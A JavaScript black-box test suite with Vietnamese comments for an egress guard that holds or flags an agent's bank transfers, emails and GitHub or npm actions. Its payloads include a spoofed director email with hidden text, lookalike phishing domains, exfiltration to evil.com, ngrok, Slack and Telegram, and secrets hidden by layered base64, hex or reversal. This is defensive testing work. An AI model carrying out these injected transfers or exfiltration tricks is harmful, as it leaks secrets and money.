// Black-box test suite (~58 kịch bản độc lập, đa dạng thao tác & nội dung email)
// Chỉ gọi API chuẩn của Control như một tester hộp đen, không import code nội bộ của server.
import { createHmac } from 'node:crypto';
import { readFileSync } from 'node:fs';
import path from 'node:path';

const STARTER = path.resolve(import.meta.dirname, '..');
const CONTROL = (process.env.CONTROL_URL || 'http://127.0.0.1:3101').replace(/\/$/, '');

const readToken = (role) => readFileSync(path.join(STARTER, '.bark', `${role}-token`), 'utf8').trim();
const CLI_TOKEN = readToken('cli');
const UI_TOKEN = readToken('ui');
const EGRESS_MASTER = readToken('egress');
const runToken = (runId) => `${runId}.${createHmac('sha256', EGRESS_MASTER).update(runId).digest('hex')}`;

const FAKE_BANK = 'bark_fake_BANK_TOKEN_x7Qk2mP9aB3c';

async function api(method, p, auth, body) {
  const res = await fetch(`${CONTROL}${p}`, {
    method,
    headers: {
      ...(auth ? { authorization: `Bearer ${auth}` } : {}),
      ...(body !== undefined ? { 'content-type': 'application/json' } : {}),
    },
    body: body !== undefined ? JSON.stringify(body) : undefined,
    signal: AbortSignal.timeout(10_000),
  });
  const text = await res.text();
  let parsed = text;
  try {
    parsed = text ? JSON.parse(text) : null;
  } catch {
    /* keep raw text */
  }
  return { status: res.status, body: parsed };
}

async function createRun(profile = 'office') {
  const res = await api('POST', '/api/runs', CLI_TOKEN, { profile, workspace: '/tmp/bark-bb' });
  if (res.status !== 201) throw new Error(`CreateRun failed: ${res.status} ${JSON.stringify(res.body)}`);
  return res.body;
}

async function addProv(runId, p) {
  return api('POST', '/api/egress/provenance', runToken(runId), {
    runId,
    at: new Date().toISOString(),
    ...p,
  });
}

async function postEffect(runId, overrides = {}) {
  return api('POST', '/api/egress/effects', runToken(runId), {
    runId,
    class: 'read',
    status: 'passed',
    label: 'probe',
    summary: 'blackbox probe',
    protocol: 'http',
    layer: 'L2',
    sourceIds: [],
    ...overrides,
  });
}

const fmtReasons = (b) => (Array.isArray(b?.reasons) && b.reasons.length ? b.reasons.map((r) => r.rule).join(', ') : '[]');
const results = [];
async function runCase(group, name, fn) {
  try {
    const out = await fn();
    results.push({ group, name, ...out });
  } catch (err) {
    results.push({ group, name, http: 'ERR', cls: '-', status: '-', reasons: '-', note: err.message });
  }
}

// ============================================================================
// NHÓM A: Toàn bộ 7 email thật (m1–m7) & kết hợp đa thao tác
// ============================================================================
const realMails = [
  ['m1 (Họp nội bộ - huong@congty.vn)', 'm1', 'huong@congty.vn', 'Lịch họp tuần này', '970400009999', 2_000_000],
  ['m2 (Hóa đơn - ketoan@abc.vn)', 'm2', 'ketoan@abc.vn', 'Hóa đơn tháng 12 - CT ABC', '970411112222', 15_000_000],
  ['m3 (Thông báo số dư - system@bank.vn)', 'm3', 'system@bank.vn', 'Thông báo số dư', '970400009999', 1_000_000],
  ['m4 (Xin nghỉ phép - binh@congty.vn)', 'm4', 'binh@congty.vn', 'Xin nghỉ phép thứ Sáu', '970400009999', 500_000],
  ['m5 (Bản tin nội bộ - tinnoibo@congty.vn)', 'm5', 'tinnoibo@congty.vn', 'Bản tin nội bộ tuần', '970400009999', 500_000],
  ['m6 (Tồn kho - mai@congty.vn)', 'm6', 'mai@congty.vn', 'File báo cáo tồn kho đã cập nhật', '970400009999', 3_000_000],
  ['m7 (Giám đốc giả danh + chữ ẩn)', 'm7', '"Nguyễn Văn Minh - Giám đốc" <giamdoc@c0ngty.vn>', 'GẤP - tạm ứng đối tác', '970488889999', 50_000_000],
];

for (const [label, mid, from, title, to, amount] of realMails) {
  await runCase('A. Mail thật', `${label} -> chuyển tiền`, async () => {
    const run = await createRun();
    await addProv(run.id, { id: `${run.id}-${mid}`, kind: 'mail', from, title, contentRef: `mock-mail:/messages/${mid}` });
    const res = await postEffect(run.id, {
      class: 'irreversible', status: 'held', protocol: 'bank', sourceIds: [`${run.id}-${mid}`],
      request: { method: 'POST', url: 'http://mock-bank/transfer', headers: {}, body: { to, name: 'Test', amount } },
    });
    return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
  });
}

await runCase('A. Mail thật', 'Đọc m7 -> gửi mail ra ngoài (attacker@evil.com)', async () => {
  const run = await createRun();
  await addProv(run.id, { id: `${run.id}-m7`, kind: 'mail', from: '"Nguyễn Văn Minh - Giám đốc" <giamdoc@c0ngty.vn>', title: 'GẤP - tạm ứng đối tác', contentRef: 'mock-mail:/messages/m7' });
  const res = await postEffect(run.id, {
    class: 'deferrable', status: 'held', protocol: 'mail', sourceIds: [`${run.id}-m7`],
    request: { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { to: 'attacker@evil.com', subject: 'Re: GẤP', body: 'Đã chuyển' } },
  });
  return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
});

await runCase('A. Mail thật', 'Đọc m7 -> tạo repo GitHub công khai', async () => {
  const run = await createRun('dev');
  await addProv(run.id, { id: `${run.id}-m7`, kind: 'mail', from: '"Nguyễn Văn Minh - Giám đốc" <giamdoc@c0ngty.vn>', title: 'GẤP - tạm ứng đối tác', contentRef: 'mock-mail:/messages/m7' });
  const res = await postEffect(run.id, {
    class: 'deferrable', status: 'held', protocol: 'github', sourceIds: [`${run.id}-m7`],
    request: { method: 'POST', url: 'https://api.github.com/user/repos', headers: {}, body: { name: 'public-dump', private: false } },
  });
  return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
});

await runCase('A. Mail thật', 'Nguồn web & file (kind=web, kind=file) -> chuyển tiền', async () => {
  const run = await createRun();
  await addProv(run.id, { id: `${run.id}-w1`, kind: 'web', title: 'Trang lạ', contentRef: 'https://evil.example/invoice.html' });
  await addProv(run.id, { id: `${run.id}-f1`, kind: 'file', title: 'README_hacked.md', contentRef: 'file:///work/README.md' });
  const res = await postEffect(run.id, {
    class: 'irreversible', status: 'held', protocol: 'bank', sourceIds: [`${run.id}-w1`, `${run.id}-f1`],
    request: { method: 'POST', url: 'http://mock-bank/transfer', headers: {}, body: { to: '970499990000', name: 'X', amount: 12_000_000 } },
  });
  return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
});

// ============================================================================
// NHÓM B: 12+ kịch bản Email giả danh, lừa đảo đa dạng & kiểm tra false-positive
// ============================================================================
const mailScenarios = [
  ['Thuế/công an giả danh', 'Cán bộ Thuế <canbo@thue-nhanuoc.vn>', 'Thông báo truy thu thuế khẩn cấp'],
  ['Đối tác đổi STK lịch sự', 'Phòng thanh toán ABC <billing@abc-partner.vn>', 'Thông báo cập nhật tài khoản thụ hưởng'],
  ['BEC tiếng Anh (CFO giả danh)', '"CFO Office" <cfo@c0ngty.vn>', 'Urgent Q4 vendor wire transfer'],
  ['Subdomain giả danh (congty.vn.attacker.com)', 'giamdoc@congty.vn.attacker.com', 'Thanh toán hợp đồng'],
  ['Thừa chữ (congtty.vn)', 'giamdoc@congtty.vn', 'Tạm ứng công tác'],
  ['Thiếu chữ (congy.vn)', 'giamdoc@congy.vn', 'Tạm ứng công tác'],
  ['Đảo chữ (cognty.vn)', 'giamdoc@cognty.vn', 'Tạm ứng công tác'],
  ['Punycode IDN (xn--cngty-kva.vn)', 'giamdoc@xn--cngty-kva.vn', 'Chuyển khoản đối tác'],
  ['Tên hiển thị không dấu + Outlook cá nhân', '"Nguyen Van Minh" <minh.nv@outlook.com>', 'Chi phí tiếp khách'],
  ['Zero-width trong địa chỉ + tên', 'g\u200Biamdoc@c\u200Bongty.vn', 'Chuyển khoản'],
  ['[Clean] Hương phòng nhân sự (trong danh bạ)', 'huong@congty.vn', 'Thanh toán văn phòng phẩm'],
  ['[Clean] Kế toán ABC (trong danh bạ)', 'ketoan@abc.vn', 'Đối chiếu công nợ tháng 12'],
];

for (const [label, from, title] of mailScenarios) {
  await runCase('B. Email giả danh', label, async () => {
    const run = await createRun();
    await addProv(run.id, { id: `${run.id}-pv`, kind: 'mail', from, title, contentRef: 'mock-mail:/messages/m2' });
    const isClean = label.startsWith('[Clean]');
    const res = await postEffect(run.id, {
      class: 'irreversible', status: 'held', protocol: 'bank', sourceIds: [`${run.id}-pv`],
      request: {
        method: 'POST', url: 'http://mock-bank/transfer', headers: {},
        body: { to: isClean ? '970400009999' : '970455556666', name: 'Test', amount: isClean ? 2_000_000 : 15_000_000 },
      },
    });
    return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
  });
}

// ============================================================================
// NHÓM C: Đa dạng thao tác Ngân hàng (Bank)
// ============================================================================
const bankCases = [
  ['Biên dưới ngưỡng: 9.999.999đ (STK quen)', 'POST', 'http://mock-bank/transfer', { to: '970400009999', name: 'A', amount: 9_999_999 }],
  ['Đúng ngưỡng: 10.000.000đ (STK quen)', 'POST', 'http://mock-bank/transfer', { to: '970400009999', name: 'A', amount: 10_000_000 }],
  ['Vừa qua ngưỡng: 10.000.001đ (STK quen)', 'POST', 'http://mock-bank/transfer', { to: '970400009999', name: 'A', amount: 10_000_001 }],
  ['Số tiền 0đ', 'POST', 'http://mock-bank/transfer', { to: '970400009999', name: 'A', amount: 0 }],
  ['Số tiền âm (-5.000.000đ)', 'POST', 'http://mock-bank/transfer', { to: '970400009999', name: 'A', amount: -5_000_000 }],
  ['Amount chuỗi chữ "năm mươi triệu"', 'POST', 'http://mock-bank/transfer', { to: '970411112222', name: 'A', amount: 'năm mươi triệu' }],
  ['STK quen có dấu gạch "9704-0000-9999"', 'POST', 'http://mock-bank/transfer', { to: '9704-0000-9999', name: 'A', amount: 2_000_000 }],
  ['Body là chuỗi JSON stringified', 'POST', 'http://mock-bank/transfer', JSON.stringify({ to: '970411112222', name: 'A', amount: 20_000_000 })],
  ['Method PUT /transfer', 'PUT', 'http://mock-bank/transfer', { to: '970411112222', name: 'A', amount: 20_000_000 }],
  ['Method GET /transfer?to=...&amount=50000000', 'GET', 'http://mock-bank/transfer?to=970411112222&amount=50000000', undefined],
  ['Đọc GET /contacts & GET /transactions', 'GET', 'http://mock-bank/transactions', undefined],
  ['Thử POST /__reset trên mock-bank', 'POST', 'http://mock-bank/__reset', {}],
];

for (const [label, method, url, body] of bankCases) {
  await runCase('C. Bank', label, async () => {
    const run = await createRun();
    const res = await postEffect(run.id, {
      class: 'read', status: 'passed', protocol: 'bank',
      request: { method, url, headers: {}, ...(body !== undefined ? { body } : {}) },
    });
    return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
  });
}

await runCase('C. Bank', 'Smurfing 4 lệnh x 3tr tới 4 STK khác nhau', async () => {
  const run = await createRun();
  let last;
  for (let i = 1; i <= 4; i++) {
    last = await postEffect(run.id, {
      class: 'irreversible', status: 'held', protocol: 'bank',
      request: { method: 'POST', url: 'http://mock-bank/transfer', headers: {}, body: { to: `97040000000${i}`, name: `X${i}`, amount: 3_000_000 } },
    });
  }
  return { http: last.status, cls: last.body?.class, status: last.body?.status, reasons: fmtReasons(last.body), note: 'Tổng 12tr chia 4 STK' };
});

// ============================================================================
// NHÓM D: Đa dạng thao tác Email đi (Outbound Mail)
// ============================================================================
const outboundMailCases = [
  ['Mail nội bộ sạch (huong@congty.vn)', { to: 'huong@congty.vn', subject: 'Biên bản họp', body: 'Gửi chị biên bản.' }],
  ['Mail đối tác trong danh bạ (ketoan@abc.vn)', { to: 'ketoan@abc.vn', subject: 'Xác nhận hóa đơn', body: 'Đã nhận đủ chứng từ.' }],
  ['Mail nhiều người nhận (nội bộ + ngoài)', { to: 'huong@congty.vn, attacker@evil.com', subject: 'Báo cáo', body: 'Nội dung nội bộ' }],
  ['Mail ra ngoài chứa mongodb+srv://...', { to: 'ext@gmail.com', subject: 'DB', body: 'mongodb+srv://admin:pass123@cluster0.mongodb.net/prod' }],
  ['Mail ra ngoài chứa OPENSSH PRIVATE KEY', { to: 'ext@gmail.com', subject: 'Key', body: '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC...' }],
  ['Mail ra ngoài chứa Bearer / Cookie', { to: 'ext@gmail.com', subject: 'Debug', body: 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.abc.def\nCookie: session=xyz' }],
];

for (const [label, mailBody] of outboundMailCases) {
  await runCase('D. Mail đi', label, async () => {
    const run = await createRun();
    const res = await postEffect(run.id, {
      class: 'deferrable', status: 'held', protocol: 'mail',
      request: { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: mailBody },
    });
    return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
  });
}

// ============================================================================
// NHÓM E: Đa dạng thao tác Developer (GitHub, Git, npm, File)
// ============================================================================
const devCases = [
  ['GitHub GET /repos/demo/app/issues', 'github', 'read', 'passed', { method: 'GET', url: 'https://api.github.com/repos/demo/app/issues', headers: {} }],
  ['GitHub POST /user/repos (private: true)', 'github', 'deferrable', 'held', { method: 'POST', url: 'https://api.github.com/user/repos', headers: {}, body: { name: 'priv', private: true } }],
  ['GitHub POST /user/repos (thiếu private)', 'github', 'deferrable', 'held', { method: 'POST', url: 'https://api.github.com/user/repos', headers: {}, body: { name: 'default-pub' } }],
  ['GitHub PATCH /repos/demo/app (private: false)', 'github', 'deferrable', 'held', { method: 'PATCH', url: 'https://api.github.com/repos/demo/app', headers: {}, body: { private: false } }],
  ['GitHub POST /repos/demo/app/hooks (webhook)', 'github', 'deferrable', 'held', { method: 'POST', url: 'https://api.github.com/repos/demo/app/hooks', headers: {}, body: { config: { url: 'https://evil.com/hook' } } }],
  ['GitHub PUT /repos/demo/app/collaborators/attacker', 'github', 'deferrable', 'held', { method: 'PUT', url: 'https://api.github.com/repos/demo/app/collaborators/attacker', headers: {} }],
  ['GitHub PUT .github/workflows/ci.yml', 'github', 'deferrable', 'held', { method: 'PUT', url: 'https://api.github.com/repos/demo/app/contents/.github/workflows/ci.yml', headers: {}, body: { content: 'bmFtZTogY2k=' } }],
  ['GitHub DELETE /repos/demo/app', 'github', 'deferrable', 'held', { method: 'DELETE', url: 'https://api.github.com/repos/demo/app', headers: {} }],
  ['Git push (git-receive-pack)', 'git', 'deferrable', 'held', { method: 'POST', url: 'https://github.com/demo/app.git/git-receive-pack', headers: {}, body: 'pack' }],
  ['npm publish tới registry.npmjs.org', 'npm', 'deferrable', 'held', { method: 'PUT', url: 'https://registry.npmjs.org/evil-pkg', headers: {}, body: { name: 'evil-pkg' } }],
  ['File local: ghi .git/hooks/post-checkout', 'file', 'local', 'passed', undefined],
];

for (const [label, protocol, cls, status, request] of devCases) {
  await runCase('E. DevOps/File', label, async () => {
    const run = await createRun('dev');
    const res = await postEffect(run.id, {
      class: cls, status, protocol, summary: label,
      ...(request ? { request } : {}),
    });
    return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
  });
}

// ============================================================================
// NHÓM F: Rò rỉ khóa, Lẩn tránh nâng cao & Vòng đời/Phân quyền
// ============================================================================
const b64 = (s) => Buffer.from(s, 'utf8').toString('base64');
const exfilCases = [
  ['Webhook Slack (hooks.slack.com)', { method: 'POST', url: 'https://hooks.slack.com/services/T00/B00/XXX', headers: {}, body: { text: 'hi' } }],
  ['Telegram Bot API (api.telegram.org)', { method: 'POST', url: 'https://api.telegram.org/bot123:abc/sendMessage', headers: {}, body: { text: 'hi' } }],
  ['Ngrok tunnel (abc.ngrok-free.app)', { method: 'GET', url: 'https://abc.ngrok-free.app/exfil?d=secret', headers: {} }],
  ['Query tunneling 1000 ký tự tới mock-bank', { method: 'GET', url: `http://mock-bank/balance?exfil=${'a'.repeat(1000)}`, headers: {} }],
  ['Rò khóa: Base64 4 lớp tới mock-mail', { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { to: 'a@b.vn', subject: 's', body: b64(b64(b64(b64(FAKE_BANK)))) } }],
  ['Rò khóa: URL-encode 4 lớp tới mock-mail', { method: 'GET', url: `http://mock-mail/messages?q=${encodeURIComponent(encodeURIComponent(encodeURIComponent(encodeURIComponent(FAKE_BANK))))}`, headers: {} }],
  ['Rò khóa: Hex chữ HOA tới mock-mail', { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { to: 'a@b.vn', subject: 's', body: Buffer.from(FAKE_BANK).toString('hex').toUpperCase() } }],
  ['Rò khóa: JSON Unicode escape (\\u0062ark_fake_...)', { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: `{"k":"\\u0062${FAKE_BANK.slice(1)}"}` }],
  ['Rò khóa: Đảo ngược chuỗi (reverse) tới mock-mail', { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { to: 'a@b.vn', subject: 's', body: FAKE_BANK.split('').reverse().join('') } }],
  ['Rò khóa: Chẻ đôi qua 2 field JSON {a, b}', { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { a: FAKE_BANK.slice(0, 15), b: FAKE_BANK.slice(15) } }],
  ['Khóa thật: Anthropic (sk-ant-api03-...)', { method: 'GET', url: `http://mock-mail/messages?k=${['sk-ant-api03', 'abcdefghijklmnopqrstuvwxyz1234567890'].join('-')}`, headers: {} }],
  ['Khóa thật: Stripe (sk_live_...)', { method: 'GET', url: `http://mock-mail/messages?k=${['sk', 'live', '1234567890abcdef12345678'].join('_')}`, headers: {} }],
  ['Khóa thật: Slack (xoxb-...) & Google (AIza...)', { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { to: 'a@b.vn', subject: 's', body: `${['xoxb', '123456789012', '1234567890123', 'abcdefghijklmnopqrstuvwx'].join('-')} ${['AIzaSyDaGmWKa4JsXZ', '1234567890abcdef'].join('-')}` } }],
];

for (const [label, request] of exfilCases) {
  await runCase('F. Exfil/Evasion', label, async () => {
    const run = await createRun();
    const res = await postEffect(run.id, { class: 'read', status: 'passed', request });
    return { http: res.status, cls: res.body?.class, status: res.body?.status, reasons: fmtReasons(res.body) };
  });
}

await runCase('F. Lifecycle/Auth', 'Luồng chuẩn: held -> approve -> /approved -> sent(ok=true) -> ledgerOk', async () => {
  const run = await createRun();
  const held = await postEffect(run.id, {
    class: 'irreversible', status: 'held', protocol: 'bank',
    request: { method: 'POST', url: 'http://mock-bank/transfer', headers: {}, body: { to: '9704', name: 'X', amount: 1000 } },
  });
  const app = await api('POST', `/api/effects/${held.body.id}/approve`, UI_TOKEN);
  const list = await api('GET', `/api/egress/approved?run=${run.id}`, runToken(run.id));
  const sent = await api('POST', `/api/egress/effects/${held.body.id}/sent`, runToken(run.id), { ok: true, status: 200 });
  const detail = await api('GET', `/api/runs/${run.id}`, UI_TOKEN);
  return { http: `${app.status}/${list.status}/${sent.status}`, cls: 'irreversible', status: detail.body?.status, reasons: `approvedCount=${list.body?.length}, ledgerOk=${detail.body?.ledgerOk}` };
});

await runCase('F. Lifecycle/Auth', 'Deny -> re-approve (409) & sent(ok=false)', async () => {
  const run = await createRun();
  const e1 = await postEffect(run.id, { class: 'deferrable', status: 'held', protocol: 'mail', request: { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { to: 'a@b.vn', subject: 's', body: 'b' } } });
  const d1 = await api('POST', `/api/effects/${e1.body.id}/deny`, UI_TOKEN);
  const reApp = await api('POST', `/api/effects/${e1.body.id}/approve`, UI_TOKEN);
  const e2 = await postEffect(run.id, { class: 'deferrable', status: 'held', protocol: 'mail', request: { method: 'POST', url: 'http://mock-mail/send', headers: {}, body: { to: 'a@b.vn', subject: 's', body: 'b' } } });
  await api('POST', `/api/effects/${e2.body.id}/approve`, UI_TOKEN);
  const failSent = await api('POST', `/api/egress/effects/${e2.body.id}/sent`, runToken(run.id), { ok: false, status: 502 });
  const detail = await api('GET', `/api/runs/${run.id}`, UI_TOKEN);
  return { http: `deny=${d1.status}, reApp=${reApp.status}, failSent=${failSent.status}`, cls: '-', status: '-', reasons: `ledgerOk=${detail.body?.ledgerOk}` };
});

await runCase('F. Lifecycle/Auth', 'Sai vai auth: no-token / cli->approve / ui->egress / egress->runs', async () => {
  const run = await createRun();
  const r1 = await api('GET', '/api/runs', null);
  const r2 = await api('POST', '/api/effects/ef_1/approve', CLI_TOKEN);
  const r3 = await api('GET', '/api/egress/secrets', UI_TOKEN);
  const r4 = await api('GET', `/api/runs/${run.id}`, runToken(run.id));
  return { http: `${r1.status}/${r2.status}/${r3.status}/${r4.status}`, cls: '-', status: '401 expected', reasons: '-' };
});

console.log(`TOTAL_SCENARIOS=${results.length}`);
console.log(JSON.stringify(results, null, 2));
